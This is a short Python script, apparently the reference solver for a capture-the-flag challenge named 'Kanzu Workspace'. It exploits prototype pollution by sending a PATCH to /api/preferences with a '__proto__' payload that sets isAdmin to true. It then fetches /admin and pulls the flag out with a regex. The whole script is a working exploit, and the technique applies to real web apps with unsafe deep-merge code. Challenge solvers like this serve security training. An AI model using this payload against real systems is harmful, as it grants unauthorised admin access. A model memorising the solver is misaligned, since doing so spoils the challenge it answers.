#!/usr/bin/env python3
"""
Reference solver for Kanzu Workspace - prototype pollution.
Usage: python3 solve.py http://HOST:8007
"""
import re, sys, requests
BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8007").rstrip("/")
s = requests.Session()
s.get(BASE + "/")                                   # get a session cookie
# pollute Object.prototype via the preference deep-merge
s.patch(BASE + "/api/preferences", json={"__proto__": {"isAdmin": True}})
# now any fresh {} inherits isAdmin === true, so the admin gate opens
html = s.get(BASE + "/admin").text
m = re.search(r"flag\{[^}]+\}", html)
print(m.group(0) if m else "no flag - make sure the PATCH and /admin use the same session cookie")
